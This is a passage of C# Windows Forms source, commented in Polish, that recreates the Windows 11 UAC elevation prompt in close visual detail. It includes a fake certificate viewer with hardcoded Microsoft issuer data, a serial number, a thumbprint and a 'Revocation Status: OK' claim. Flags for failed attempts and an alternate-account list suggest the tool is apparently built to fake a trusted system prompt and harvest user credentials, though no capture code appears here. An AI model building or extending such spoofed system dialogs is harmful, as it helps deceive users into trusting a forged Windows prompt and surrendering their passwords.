                using (SolidBrush cb = new SolidBrush(circleBg))
                    g.FillEllipse(cb, avX, avY, avS, avS);
                using (SolidBrush ub = new SolidBrush(userFg))
                {
                    g.FillEllipse(ub, icx - 3.6f, icy - 6.8f, 7.2f, 7.2f);
                    using (GraphicsPath body = new GraphicsPath())
                    {
                        body.AddPie(icx - 6.8f, icy + 1.6f, 13.6f, 11.2f, 180f, 180f);
                        g.FillPath(ub, body);
                    }
                }
            }

            Rectangle textRect = new Rectangle(76, 0, Math.Max(40, rect.Width - 84), rect.Height);
            using (Font f = new Font("Segoe UI", 10))
            {
                TextRenderer.DrawText(g, label ?? "", f, textRect, TEXT,
                    TextFormatFlags.Left | TextFormatFlags.VerticalCenter | TextFormatFlags.EndEllipsis);
            }
        }
        catch { }
    }


    // ═══════════════════════════════════════════════════════════════════
    //  9. AKCJE PRZYCISKÓW — co się dzieje po "Tak" i "Nie"
    // ═══════════════════════════════════════════════════════════════════

    // "Nie" albo X albo ESC → zamknij program
    static void OnCancel(object sender, EventArgs e)
    {
        ExitWithOptionalDelay();
    }

    static void ExitWithOptionalDelay()
    {
        isExitingProgram = true;
        try { if (dialog != null) dialog.Hide(); } catch { }
        try { if (overlay != null) overlay.Hide(); } catch { }
        if (CLOSE_DELAY_MS > 0)
            try { System.Threading.Thread.Sleep(CLOSE_DELAY_MS); } catch { }
        try { if (dialog != null) dialog.Close(); } catch { }
        try { if (overlay != null) overlay.Close(); } catch { }
        try { Application.Exit(); }
        catch { try { Environment.Exit(0); } catch { } }
    }

    // Kliknięcie w link "Pokaż informacje o certyfikacie wydawcy"
    static void OnShowCertificate(object sender, EventArgs e)
    {
        try
        {
            if (CERT_DELAY_MS <= 0)
            {
                ShowCertificateDialog();
                return;
            }
            Timer certTimer = new Timer();
            certTimer.Interval = CERT_DELAY_MS;
            certTimer.Tick += delegate(object s, EventArgs ev)
            {
                try { certTimer.Stop(); certTimer.Dispose(); } catch { }
                ShowCertificateDialog();
            };
            certTimer.Start();
        }
        catch { }
    }

    static Bitmap BuildCertBadgeBitmap(int w, int h, int badgeType)
    {
        // badgeType: -1 = duży certyfikat (pieczęć + wstążki), 0 = zwykłe pole, 1 = rozszerzenie (zielona strzałka), 2 = krytyczne (!), 3 = właściwość
        Bitmap bmp = new Bitmap(w, h, System.Drawing.Imaging.PixelFormat.Format32bppArgb);
        using (Graphics g = Graphics.FromImage(bmp))
        {
            g.SmoothingMode = SmoothingMode.AntiAlias;
            g.Clear(Color.Transparent);

            float pad = (w <= 18) ? 1f : 2f;
            float docW = w - pad * 2 - (w <= 18 ? 2f : 5f);
            float docH = h - pad * 2 - (w <= 18 ? 2f : 6f);

            // Papier certyfikatu
            using (SolidBrush paper = new SolidBrush(Color.FromArgb(252, 249, 236)))
            using (Pen border = new Pen(Color.FromArgb(145, 138, 120), 1f))
            {
                g.FillRectangle(paper, pad, pad, docW, docH);
                g.DrawRectangle(border, pad, pad, docW, docH);
            }

            // Linie tekstu na certyfikacie
            using (Pen linePen = new Pen(Color.FromArgb(165, 165, 165), (w <= 18 ? 1f : 1.5f)))
            {
                int count = (w <= 18) ? 3 : 4;
                for (int i = 0; i < count; i++)
                {
                    float ly = pad + (docH * (0.25f + i * 0.16f));
                    float lx1 = pad + docW * 0.16f;
                    float lx2 = pad + docW * (i == 0 ? 0.65f : 0.78f);
                    g.DrawLine(linePen, lx1, ly, lx2, ly);
                }
            }

            if (badgeType <= 0)
            {
                // Złota pieczęć i niebieskie wstążki w prawym dolnym rogu
                float sx = pad + docW - (w <= 18 ? 5f : 10f);
                float sy = pad + docH - (w <= 18 ? 5f : 9f);
                float sr = (w <= 18) ? 5.5f : 11f;

                using (SolidBrush rib = new SolidBrush(Color.FromArgb(40, 105, 185)))
                {
                    g.FillRectangle(rib, sx + sr * 0.18f, sy + sr * 0.55f, sr * 0.28f, sr * 0.75f);
                    g.FillRectangle(rib, sx + sr * 0.54f, sy + sr * 0.55f, sr * 0.28f, sr * 0.75f);
                }
                using (SolidBrush gold = new SolidBrush(Color.FromArgb(236, 185, 45)))
                using (Pen goldBrd = new Pen(Color.FromArgb(175, 125, 20), 1f))
                {
                    g.FillEllipse(gold, sx, sy, sr, sr);
                    g.DrawEllipse(goldBrd, sx, sy, sr, sr);
                }
            }
            else if (badgeType == 1)
            {
                // Zielone kółeczko rozszerzenia w prawym dolnym rogu (lub lewym dolnym jak na screenie 4)
                using (SolidBrush gr = new SolidBrush(Color.FromArgb(72, 168, 66)))
                using (Pen grBrd = new Pen(Color.FromArgb(45, 120, 40), 1f))
                {
                    g.FillEllipse(gr, 0.5f, h - 8.5f, 8f, 8f);
                    g.DrawEllipse(grBrd, 0.5f, h - 8.5f, 8f, 8f);
                }
                using (Pen wp = new Pen(Color.White, 1.2f))
                {
                    g.DrawLine(wp, 4.5f, h - 6.5f, 4.5f, h - 2.5f);
                }
            }
            else if (badgeType == 2)
            {
                // Żółty trójkącik ostrzegawczy (krytyczne rozszerzenie)
                PointF[] tri = new PointF[] {
                    new PointF(4.5f, h - 9f),
                    new PointF(0.5f, h - 1f),
                    new PointF(8.5f, h - 1f)
                };
                using (SolidBrush yb = new SolidBrush(Color.FromArgb(245, 205, 50)))
                using (Pen ob = new Pen(Color.FromArgb(155, 115, 15), 1f))
                {
                    g.FillPolygon(yb, tri);
                    g.DrawPolygon(ob, tri);
                }
            }
            else if (badgeType == 3)
            {
                // Szary dokument właściwości
                using (SolidBrush gb = new SolidBrush(Color.FromArgb(230, 232, 236)))
                using (Pen gBrd = new Pen(Color.FromArgb(130, 135, 145), 1f))
                {
                    g.FillRectangle(gb, 2f, 1.5f, w - 5f, h - 3f);
                    g.DrawRectangle(gBrd, 2f, 1.5f, w - 5f, h - 3f);
                }
                using (Pen lp = new Pen(Color.FromArgb(145, 150, 160), 1f))
                {
                    g.DrawLine(lp, 4f, 5f, w - 5f, 5f);
                    g.DrawLine(lp, 4f, 8f, w - 5f, 8f);
                    g.DrawLine(lp, 4f, 11f, w - 6f, 11f);
                }
            }
        }
        return bmp;
    }

    static void ShowCertificateDialog()
    {
        Form cf = new BufferedForm();
        string issuedTo = string.IsNullOrEmpty(CERT_ISSUED_TO) ? (isEnglish ? "Certificate" : "Certyfikat") : CERT_ISSUED_TO;
        string issuedBy = string.IsNullOrEmpty(CERT_ISSUED_BY) ? issuedTo : CERT_ISSUED_BY;
        string rootCa   = string.IsNullOrEmpty(CERT_ROOT_CA) ? issuedBy : CERT_ROOT_CA;

        cf.Text = issuedTo;
        cf.ClientSize = new Size(406, 466);
        cf.FormBorderStyle = FormBorderStyle.FixedDialog;
        cf.MaximizeBox = false;
        cf.MinimizeBox = false;
        cf.ShowInTaskbar = false;
        cf.StartPosition = FormStartPosition.CenterParent;
        cf.TopMost = true;
        cf.BackColor = Color.FromArgb(240, 240, 240);
        cf.Font = new Font("Segoe UI", 9);

        Bitmap icoBmp = BuildCertBadgeBitmap(16, 16, 0);
        try { cf.Icon = Icon.FromHandle(icoBmp.GetHicon()); } catch { }

        TabControl tabs = new TabControl();
        tabs.Location = new Point(10, 10);
        tabs.Size = new Size(386, 412);
        tabs.Font = new Font("Segoe UI", 9);

        TabPage tabGeneral = new TabPage(isEnglish ? "General" : "Ogólne");
        TabPage tabDetails = new TabPage(isEnglish ? "Details" : "Szczegóły");
        TabPage tabPath    = new TabPage(isEnglish ? "Certification Path" : "Ścieżka certyfikacji");
        tabGeneral.BackColor = Color.White;
        tabDetails.BackColor = Color.FromArgb(240, 240, 240);
        tabPath.BackColor    = Color.FromArgb(240, 240, 240);
        tabs.TabPages.Add(tabGeneral);
        tabs.TabPages.Add(tabDetails);
        tabs.TabPages.Add(tabPath);
        cf.Controls.Add(tabs);

        // ════════════ ZAKŁADKA 1: OGÓLNE ════════════
        Panel genBox = new Panel();
        genBox.Location = new Point(14, 14);
        genBox.Size = new Size(350, 316);
        genBox.BackColor = Color.White;
        genBox.Paint += delegate(object s, PaintEventArgs e)
        {
            using (Pen bp = new Pen(Color.FromArgb(165, 165, 165), 1f))
                e.Graphics.DrawRectangle(bp, 0, 0, genBox.Width - 1, genBox.Height - 1);
            using (Pen dp = new Pen(Color.FromArgb(60, 60, 60), 1f))
            {
                e.Graphics.DrawLine(dp, 8, 52, genBox.Width - 9, 52);
                e.Graphics.DrawLine(dp, 8, 190, genBox.Width - 9, 190);
            }
        };
        tabGeneral.Controls.Add(genBox);

        Bitmap bigCertBmp = BuildCertBadgeBitmap(40, 36, -1);
        PictureBox pbCert = new PictureBox();
        pbCert.Image = bigCertBmp;
        pbCert.Location = new Point(12, 9);
        pbCert.Size = new Size(40, 36);
        pbCert.BackColor = Color.White;
        genBox.Controls.Add(pbCert);

        Label lblCertInfo = new Label();
        lblCertInfo.Text = isEnglish ? "Certificate Information" : "Informacje o certyfikacie";
        lblCertInfo.Font = new Font("Segoe UI", 9.5f, FontStyle.Bold);
        lblCertInfo.Location = new Point(62, 18);
        lblCertInfo.AutoSize = true;
        genBox.Controls.Add(lblCertInfo);

        Label lblPurposeHdr = new Label();
        lblPurposeHdr.Text = isEnglish ? "This certificate is intended for the following purpose(s):" : "Ten certyfikat jest przeznaczony do:";
        lblPurposeHdr.Font = new Font("Segoe UI", 9, FontStyle.Bold);
        lblPurposeHdr.Location = new Point(12, 62);
        lblPurposeHdr.AutoSize = true;
        genBox.Controls.Add(lblPurposeHdr);

        StringBuilder purpSb = new StringBuilder();
        string rawPurp = (CERT_PURPOSES ?? "").Replace("\r\n", "\n");
        foreach (string rawLine in rawPurp.Split('\n'))
        {
            string line = rawLine.Trim();
            if (!string.IsNullOrEmpty(line))
            {
                if (purpSb.Length > 0) purpSb.Append("\r\n");
                purpSb.Append("•  ").Append(line);
            }
        }
        Label lblPurposes = new Label();
        lblPurposes.Text = purpSb.ToString();
        lblPurposes.Font = new Font("Segoe UI", 9);
        lblPurposes.Location = new Point(22, 84);
        lblPurposes.Size = new Size(316, 100);
        genBox.Controls.Add(lblPurposes);

        Label lblIssuedToKey = new Label();
        lblIssuedToKey.Text = isEnglish ? "Issued to:" : "Wystawiony dla:";
        lblIssuedToKey.Font = new Font("Segoe UI", 9, FontStyle.Bold);
        lblIssuedToKey.Location = new Point(12, 204);
        lblIssuedToKey.AutoSize = true;
        genBox.Controls.Add(lblIssuedToKey);

        Label lblIssuedToVal = new Label();
        lblIssuedToVal.Text = issuedTo;
        lblIssuedToVal.Font = new Font("Segoe UI", 9);
        lblIssuedToVal.Location = new Point(126, 204);
        lblIssuedToVal.Size = new Size(216, 22);
        genBox.Controls.Add(lblIssuedToVal);

        Label lblIssuedByKey = new Label();
        lblIssuedByKey.Text = isEnglish ? "Issued by:" : "Wystawiony przez:";
        lblIssuedByKey.Font = new Font("Segoe UI", 9, FontStyle.Bold);
        lblIssuedByKey.Location = new Point(12, 236);
        lblIssuedByKey.AutoSize = true;
        genBox.Controls.Add(lblIssuedByKey);

        Label lblIssuedByVal = new Label();
        lblIssuedByVal.Text = issuedBy;
        lblIssuedByVal.Font = new Font("Segoe UI", 9);
        lblIssuedByVal.Location = new Point(126, 236);
        lblIssuedByVal.Size = new Size(216, 22);
        genBox.Controls.Add(lblIssuedByVal);

        Label lblValidFromKey = new Label();
        lblValidFromKey.Text = isEnglish ? "Valid from" : "Ważny od";
        lblValidFromKey.Font = new Font("Segoe UI", 9, FontStyle.Bold);
        lblValidFromKey.Location = new Point(12, 268);
        lblValidFromKey.AutoSize = true;
        genBox.Controls.Add(lblValidFromKey);

        Label lblValidFromVal = new Label();
        lblValidFromVal.Text = CERT_VALID_FROM;
        lblValidFromVal.Font = new Font("Segoe UI", 9);
        lblValidFromVal.Location = new Point(lblValidFromKey.Right + 4, 268);
        lblValidFromVal.AutoSize = true;
        genBox.Controls.Add(lblValidFromVal);

        Label lblValidToKey = new Label();
        lblValidToKey.Text = isEnglish ? "to" : "do";
        lblValidToKey.Font = new Font("Segoe UI", 9, FontStyle.Bold);
        lblValidToKey.Location = new Point(lblValidFromVal.Right + 6, 268);
        lblValidToKey.AutoSize = true;
        genBox.Controls.Add(lblValidToKey);

        Label lblValidToVal = new Label();
        lblValidToVal.Text = CERT_VALID_TO;
        lblValidToVal.Font = new Font("Segoe UI", 9);
        lblValidToVal.Location = new Point(lblValidToKey.Right + 4, 268);
        lblValidToVal.AutoSize = true;
        genBox.Controls.Add(lblValidToVal);

        Button btnStmt = new Button();
        btnStmt.Text = isEnglish ? "Issuer Statement" : "Oświadczenie wydawcy";
        btnStmt.Location = new Point(218, 344);
        btnStmt.Size = new Size(146, 25);
        btnStmt.Enabled = false;
        tabGeneral.Controls.Add(btnStmt);

        // ════════════ ZAKŁADKA 2: SZCZEGÓŁY ════════════
        Label lblShow = new Label();
        lblShow.Text = isEnglish ? "Show:" : "Pokaż:";
        lblShow.Location = new Point(12, 16);
        lblShow.AutoSize = true;
        tabDetails.Controls.Add(lblShow);

        ComboBox cmbFilter = new ComboBox();
        cmbFilter.DropDownStyle = ComboBoxStyle.DropDownList;
        cmbFilter.Location = new Point(58, 12);
        cmbFilter.Size = new Size(192, 24);
        cmbFilter.Items.Add(isEnglish ? "<All>" : "<Wszyscy>");
        cmbFilter.Items.Add(isEnglish ? "Version 1 fields only" : "Tylko pola wersji 1");
        cmbFilter.Items.Add(isEnglish ? "Extensions only" : "Tylko rozszerzenia");
        cmbFilter.Items.Add(isEnglish ? "Properties only" : "Tylko właściwości");
        cmbFilter.SelectedIndex = 0;
        tabDetails.Controls.Add(cmbFilter);

        ImageList ilDetails = new ImageList();
        ilDetails.ImageSize = new Size(16, 16);
        ilDetails.ColorDepth = ColorDepth.Depth32Bit;
        ilDetails.Images.Add(BuildCertBadgeBitmap(16, 16, 0));
        ilDetails.Images.Add(BuildCertBadgeBitmap(16, 16, 1));
        ilDetails.Images.Add(BuildCertBadgeBitmap(16, 16, 2));
        ilDetails.Images.Add(BuildCertBadgeBitmap(16, 16, 3));

        ListView lv = new ListView();
        lv.Location = new Point(12, 44);
        lv.Size = new Size(354, 174);
        lv.View = View.Details;
        lv.FullRowSelect = true;
        lv.HideSelection = false;
        lv.MultiSelect = false;
        lv.SmallImageList = ilDetails;
        lv.Columns.Add(isEnglish ? "Field" : "Pole", 174);
        lv.Columns.Add(isEnglish ? "Value" : "Wartość", 158);
        tabDetails.Controls.Add(lv);

        TextBox txtDetailVal = new TextBox();
        txtDetailVal.Location = new Point(12, 228);
        txtDetailVal.Size = new Size(354, 112);
        txtDetailVal.Multiline = true;
        txtDetailVal.ReadOnly = true;
        txtDetailVal.BackColor = Color.White;
        txtDetailVal.ScrollBars = ScrollBars.Vertical;
        txtDetailVal.Font = new Font("Segoe UI", 9);
        tabDetails.Controls.Add(txtDetailVal);

        string serial = string.IsNullOrEmpty(CERT_SERIAL) ? "330000059b7abc51a19e7124ab00010000059b" : CERT_SERIAL;
        string thumb  = string.IsNullOrEmpty(CERT_THUMBPRINT) ? "dc91e564d5bc1e3a8e02d6a8711c48927518229d" : CERT_THUMBPRINT;

        string rsaDetail =
            "30 82 01 0a 02 82 01 01 00 a1 e4 dd 1a 76\r\n" +
            "29 53 19 ad 68 06 3f dc b6 52 f8 19 e5 6f\r\n" +
            "d6 4d 24 31 31 e8 a7 9b d9 68 be 0a 5c 84\r\n" +
            "ef dd b0 40 8f 55 94 b3 7e 56 14 df 81 b0\r\n" +
            "2b 0e 8d 99 72 49 38 8f b5 02 4f ca 59 73\r\n" +
            "a7 d6 9c 9d 29 82 02 a8 c7 d2 a0 85 e1 8e\r\n" +
            "12 92 7c 15 d1 53 c4 a1 0e 84 31 5b da 33\r\n" +
            "a3 86 2e 2b bf e9 3b 14 8b a1 15 24 e8 b2\r\n" +
            "6f a7 c9 0f 05 4e 7f 65 e0 46 c9 3e 06 94";

        System.Collections.Generic.List<string[]> certRowsList = new System.Collections.Generic.List<string[]>();
        if (!string.IsNullOrEmpty(CERT_DETAILS_DATA))
        {
            string rawData = CERT_DETAILS_DATA.Replace("\r\n", "\n");
            foreach (string rawRow in rawData.Split('\n'))
            {
                if (string.IsNullOrEmpty(rawRow)) continue;
                string[] parts = rawRow.Split(new string[] { "||" }, StringSplitOptions.None);
                if (parts.Length >= 5)
                {
                    certRowsList.Add(new string[] {
                        parts[0],
                        parts[1],
                        parts[2],
                        parts[3],
                        parts[4].Replace("<NL>", "\r\n")
                    });
                }
            }
        }

        if (certRowsList.Count == 0)
        {
            certRowsList.AddRange(new string[][] {
                new string[] { "v1", "0", isEnglish ? "Version" : "Wersja", "V3", "V3" },
                new string[] { "v1", "0", isEnglish ? "Serial number" : "Numer seryjny", serial, serial },
                new string[] { "v1", "0", isEnglish ? "Signature algorithm" : "Algorytm podpisu", "sha256RSA", "sha256RSA" },
                new string[] { "v1", "0", isEnglish ? "Signature hash algorithm" : "Algorytm wyznaczania wartości skrótu podpisu", "sha256", "sha256" },
                new string[] { "v1", "0", isEnglish ? "Issuer" : "Wystawca", issuedBy, "CN = " + issuedBy + "\r\nO = Microsoft Corporation\r\nL = Redmond\r\nS = Washington\r\nC = US" },
                new string[] { "v1", "0", isEnglish ? "Valid from" : "Ważny od", "Thursday, April 16, 2026 8:09:12 AM", "Thursday, April 16, 2026 8:09:12 AM" },
                new string[] { "v1", "0", isEnglish ? "Valid to" : "Ważny do", "Saturday, October 17, 2026 8:09:12 AM", "Saturday, October 17, 2026 8:09:12 AM" },
                new string[] { "v1", "0", isEnglish ? "Subject" : "Podmiot", issuedTo, "CN = " + issuedTo + "\r\nO = Microsoft Corporation\r\nL = Redmond\r\nS = Washington\r\nC = US" },
                new string[] { "v1", "0", isEnglish ? "Public key" : "Klucz publiczny", "RSA (2048 Bits)", rsaDetail },
                new string[] { "v1", "0", isEnglish ? "Public key parameters" : "Parametry klucza publicznego", "05 00", "05 00" },
                new string[] { "ext", "1", isEnglish ? "Enhanced Key Usage" : "Ulepszone użycie klucza",
                    isEnglish ? "Windows System Component Verification (1.3.6.1.4.1.311.10.3.6)" : "Weryfikacja składników systemu Windows (1.3.6.1.4.1.311.10.3.6)",
                    isEnglish ? "Windows System Component Verification (1.3.6.1.4.1.311.10.3.6)" : "Weryfikacja składników systemu Windows (1.3.6.1.4.1.311.10.3.6)" },
                new string[] { "ext", "1", isEnglish ? "Subject Key Identifier" : "Identyfikator klucza podmiotu", "1343bfb4ee0ec62e549e9bad3112cb8043ca2e9d", "1343bfb4ee0ec62e549e9bad3112cb8043ca2e9d" },
                new string[] { "ext", "1", isEnglish ? "Subject Alternative Name" : "Alternatywna nazwa podmiotu",
                    isEnglish ? "Directory Address:SERIALNUMBER=230865+505298" : "Adres katalogu:SERIALNUMBER=230865+505298",
                    isEnglish ? "Directory Address:\r\nSERIALNUMBER=230865+505298" : "Adres katalogu:\r\nSERIALNUMBER=230865+505298" },
                new string[] { "ext", "1", isEnglish ? "Authority Key Identifier" : "Identyfikator klucza urzędu",
                    isEnglish ? "KeyID=a92902398e16c49778cd90f99e4f9ae17c95af19" : "Identyfikator klucza=a92902398e16c49778cd90f99e4f9ae17c95af19",
                    isEnglish ? "KeyID=a92902398e16c49778cd90f99e4f9ae17c95af19" : "Identyfikator klucza=a92902398e16c49778cd90f99e4f9ae17c95af19" },
                new string[] { "ext", "1", isEnglish ? "CRL Distribution Points" : "Punkty dystrybucji listy CRL",
                    isEnglish ? "[1]CRL Distribution Point: Name=http://www.microsoft.com/pkiops/crl/MicWinProPCA2011_2011-10-19.crl" : "[1]Punkt dystrybucji listy CRL: Nazwa punktu dystrybucji: http://www.microsoft.com/pkiops/crl/MicWinProPCA2011_2011-10-19.crl",
                    isEnglish ? "[1]CRL Distribution Point\r\n     Distribution Point Name:\r\n          Full Name:\r\n               URL=http://www.microsoft.com/pkiops/crl/MicWinProPCA2011_2011-10-19.crl" : "[1]Punkt dystrybucji listy CRL\r\n     Nazwa punktu dystrybucji:\r\n          Pełna nazwa:\r\n               URL=http://www.microsoft.com/pkiops/crl/MicWinProPCA2011_2011-10-19.crl" },
                new string[] { "ext", "1", isEnglish ? "Authority Information Access" : "Dostęp do informacji o urzędzie",
                    isEnglish ? "[1]Authority Info Access: Access Method=Certification Authority Issuer" : "[1]Dostęp do informacji o urzędzie: Metoda dostępu=Urząd certyfikacji - wystawca (1.3.6.1.5.5.7.48.2)",
                    isEnglish ? "[1]Authority Info Access\r\n     Access Method=Certification Authority Issuer (1.3.6.1.5.5.7.48.2)\r\n     Alternative Name:\r\n          URL=http://www.microsoft.com/pkiops/certs/MicWinProPCA2011_2011-10-19.crt" : "[1]Dostęp do informacji o urzędzie\r\n     Metoda dostępu=Urząd certyfikacji - wystawca (1.3.6.1.5.5.7.48.2)\r\n     Nazwa zapasowa:\r\n          Adres\r\nURL=http://www.microsoft.com/pkiops/certs/MicWinProPCA2011_2011-10-19.crt" },
                new string[] { "ext", "2", isEnglish ? "Basic Constraints" : "Podstawowe warunki ograniczeń",
                    isEnglish ? "Subject Type=End Entity, Path Length Constraint=None" : "Typ podmiotu=Jednostka końcowa, Warunki ograniczające długości ścieżki=Brak",
                    isEnglish ? "Subject Type=End Entity\r\nPath Length Constraint=None" : "Typ podmiotu=Jednostka końcowa\r\nWarunki ograniczające długości ścieżki=Brak" },
                new string[] { "prop", "3", isEnglish ? "Thumbprint" : "Odcisk palca", thumb, thumb },
                new string[] { "prop", "3", isEnglish ? "Extended Error Info" : "Rozszerzone informacje o błędach",
                    isEnglish ? "Revocation Status: OK" : "Stan odwołania: OK",
                    isEnglish ? "Revocation Status: OK" : "Stan odwołania: OK" }
            });
        }
        string[][] certRows = certRowsList.ToArray();

        Action populateDetails = delegate()
        {
            lv.Items.Clear();
            txtDetailVal.Text = "";
            int idx = cmbFilter.SelectedIndex;
            foreach (string[] r in certRows)
            {
                if (idx == 1 && r[0] != "v1") continue;
                if (idx == 2 && r[0] != "ext") continue;
                if (idx == 3 && r[0] != "prop") continue;
                ListViewItem lvi = new ListViewItem(r[2], int.Parse(r[1]));
                lvi.SubItems.Add(r[3]);
                lvi.Tag = r[4];
                lv.Items.Add(lvi);
            }
        };
        populateDetails();

        cmbFilter.SelectedIndexChanged += delegate(object s, EventArgs ev) { populateDetails(); };
        lv.SelectedIndexChanged += delegate(object s, EventArgs ev)
        {
            if (lv.SelectedItems.Count > 0)
                txtDetailVal.Text = lv.SelectedItems[0].Tag as string ?? "";
            else
                txtDetailVal.Text = "";
        };

        Button btnEditProps = new Button();
        btnEditProps.Text = isEnglish ? "Edit Properties..." : "Edytuj właściwości...";
        btnEditProps.Location = new Point(128, 350);
        btnEditProps.Size = new Size(132, 25);
        btnEditProps.Enabled = false;
        tabDetails.Controls.Add(btnEditProps);

        Button btnCopyFile = new Button();
        btnCopyFile.Text = isEnglish ? "Copy to File..." : "Kopiuj do pliku...";
        btnCopyFile.Location = new Point(266, 350);
        btnCopyFile.Size = new Size(100, 25);
        btnCopyFile.Enabled = false;
        tabDetails.Controls.Add(btnCopyFile);

        // ════════════ ZAKŁADKA 3: ŚCIEŻKA CERTYFIKACJI ════════════
        GroupBox gbPath = new GroupBox();
        gbPath.Text = isEnglish ? "Certification path" : "Ścieżka certyfikacji";
        gbPath.Location = new Point(12, 10);
        gbPath.Size = new Size(354, 272);
        tabPath.Controls.Add(gbPath);

        ImageList ilPath = new ImageList();
        ilPath.ImageSize = new Size(16, 16);
        ilPath.ColorDepth = ColorDepth.Depth32Bit;
        ilPath.Images.Add(BuildCertBadgeBitmap(16, 16, 0));

        TreeView tv = new TreeView();
        tv.Location = new Point(12, 20);
        tv.Size = new Size(330, 208);
        tv.ImageList = ilPath;
        tv.ShowLines = true;
        tv.ShowPlusMinus = false;
        tv.ShowRootLines = false;
        tv.HideSelection = false;

        TreeNode leafNode = null;
        string[] customChain = string.IsNullOrEmpty(CERT_CHAIN_NODES)
            ? new string[0]
            : CERT_CHAIN_NODES.Split(new char[] { '\n' }, StringSplitOptions.RemoveEmptyEntries);
        if (customChain.Length >= 1)
        {
            TreeNode parentNode = null;
            for (int ci = 0; ci < customChain.Length; ci++)
            {
                string label = customChain[ci].Trim();
                if (string.IsNullOrEmpty(label)) continue;
                TreeNode tn = new TreeNode(label, 0, 0);
                if (parentNode == null) tv.Nodes.Add(tn);
                else parentNode.Nodes.Add(tn);
                parentNode = tn;
                leafNode = tn;
            }
        }
        if (leafNode == null)
        {
            TreeNode rootNode = new TreeNode(rootCa, 0, 0);
            TreeNode midNode  = new TreeNode(issuedBy, 0, 0);
            leafNode = new TreeNode(issuedTo, 0, 0);
            midNode.Nodes.Add(leafNode);
            rootNode.Nodes.Add(midNode);
            tv.Nodes.Add(rootNode);
        }
        tv.ExpandAll();
        tv.SelectedNode = leafNode;
        gbPath.Controls.Add(tv);

        Button btnViewCert = new Button();
        btnViewCert.Text = isEnglish ? "View Certificate" : "Wyświetl certyfikat";
        btnViewCert.Location = new Point(222, 236);
        btnViewCert.Size = new Size(120, 25);
        btnViewCert.Enabled = false;
        gbPath.Controls.Add(btnViewCert);

        Label lblCertStatus = new Label();
        lblCertStatus.Text = isEnglish ? "Certificate status:" : "Stan certyfikatu:";
        lblCertStatus.Location = new Point(12, 290);
        lblCertStatus.AutoSize = true;
        tabPath.Controls.Add(lblCertStatus);

        TextBox txtStatus = new TextBox();
        txtStatus.Location = new Point(12, 310);
        txtStatus.Size = new Size(354, 62);
        txtStatus.Multiline = true;
        txtStatus.ReadOnly = true;
        txtStatus.BackColor = Color.White;
        txtStatus.Text = CERT_STATUS;
        tabPath.Controls.Add(txtStatus);

        Button btnOk = new Button();
        btnOk.Text = "OK";
        btnOk.Location = new Point(318, 430);
        btnOk.Size = new Size(76, 25);
        btnOk.DialogResult = DialogResult.OK;
        cf.Controls.Add(btnOk);
        cf.AcceptButton = btnOk;
        cf.CancelButton = btnOk;

        cf.ShowDialog(dialog);
        cf.Dispose();
        try { icoBmp.Dispose(); } catch { }
        try { bigCertBmp.Dispose(); } catch { }
    }

    // Dynamiczne dopasowanie wysokości okna (jak oryginalny Win11 UAC na 1920x1080: 653 -> 675 -> max 758,
    // z bezpiecznym ograniczeniem do WorkingArea dla mniejszych laptopów i wyższych skal DPI)
    static void ResizeDialogForState()
    {
        try
        {
            if (dialog == null) return;
            int titleBarH = (UI_PRESET == "v2") ? 38 : 36;
            Rectangle scr = Screen.PrimaryScreen.WorkingArea;
            if (scr.Height < 200) scr = Screen.PrimaryScreen.Bounds;

            int capH = (UI_PRESET == "v2")
                ? Math.Min(Math.Max(baseDialogH, 758), Math.Max(420, scr.Height - 40))
                : Math.Max(baseDialogH, scr.Height - 16);

            int neededH = RelayoutBodyPass();
            int targetH = Math.Min(capH, Math.Max(baseDialogH, titleBarH + neededH + BAR_H));

            // W oryginalnym UAC po rozwinięciu "Więcej opcji" okno rośnie do pełnej wysokości capH (np. 758 px)
            if (moreOptionsExpanded && UI_PRESET == "v2")
                targetH = Math.Max(targetH, Math.Min(capH, titleBarH + neededH + BAR_H));

            dialog.Height = targetH;
            if (scrollArea != null)   scrollArea.Height = Math.Max(60, targetH - titleBarH - BAR_H);
            if (buttonBarRef != null) buttonBarRef.Top = targetH - BAR_H;

            // W oryginalnym Win11 UAC podczas rozwijania (1920x1080: H=758 → T=203, B=960)
            // okno wyrównuje się lekko wyżej (~+4% od środka ekranu), żeby nie wisieć przy samym dole.
            Rectangle fullScr = Screen.PrimaryScreen.Bounds;
            if (!DIALOG_POS_CUSTOM && UI_PRESET == "v2")
            {
                int effYpct = (detailsShown || moreOptionsExpanded || hasFailedAttempt) ? 4 : DIALOG_OFFSET_Y_PCT;
                if (effYpct < -50) effYpct = -50; if (effYpct > 50) effYpct = 50;
                int py = (fullScr.Height - dialog.Height) / 2 + (fullScr.Height * effYpct) / 100;
                if (py < 8) py = 8;
                if (py + dialog.Height > scr.Bottom - 8) py = Math.Max(8, scr.Bottom - 8 - dialog.Height);
                dialog.Top = py;
            }
            else if (dialog.Top + dialog.Height > scr.Bottom - 8)
                dialog.Top = Math.Max(scr.Top + 8, scr.Bottom - 8 - dialog.Height);
            else if (!detailsShown && !hasFailedAttempt && !moreOptionsExpanded)
            {
                int ypct = DIALOG_OFFSET_Y_PCT;
                if (ypct < -50) ypct = -50; if (ypct > 50) ypct = 50;
                int py = scr.Top + (scr.Height - dialog.Height) / 2 + (scr.Height * ypct) / 100;
                if (py < scr.Top) py = scr.Top;
                if (py + dialog.Height > scr.Bottom) py = Math.Max(scr.Top, scr.Bottom - dialog.Height);
                dialog.Top = py;
            }

            try
            {
                dialog.Region = new Region(RoundRect(0, 0, dialog.Width, dialog.Height, CORNER));
                if (buttonBarRef != null)
                    buttonBarRef.Region = new Region(BottomRoundRect(0, 0, dialog.Width, BAR_H, CORNER));
            } catch { }

            RelayoutBody();
            try { dialog.Invalidate(); } catch { }
        }
        catch { }
    }

    // Kliknięcie w link "Pokaż więcej szczegółów" (i drugi raz → ukrycie)
    static void OnToggleDetails(object sender, EventArgs e)
    {
        try
        {
            detailsShown = !detailsShown;
            if (moreLink != null) moreLink.Text = detailsShown ? DETAILS_LINK_HIDE : DETAILS_LINK;
            SetScrollPos(0);
            ResizeDialogForState();
        }
        catch { /* nie ma crasha — przycisk po prostu nic nie zrobi */ }
    }

    // Kliknięcie w link "Więcej opcji" — rozwija/zwija listę kont (NIE zwija się samo po wyborze "Użyj innego konta")
    static void OnToggleMoreOptions(object sender, EventArgs e)
    {
        try
        {
            moreOptionsExpanded = !moreOptionsExpanded;
            ResizeDialogForState();
            if (moreOptionsExpanded && maxScrollPos > 0 && UI_PRESET == "v2")
                SetScrollPos(Math.Min(maxScrollPos, 54));
            else if (!moreOptionsExpanded)
                SetScrollPos(0);
        }
        catch { }
    }

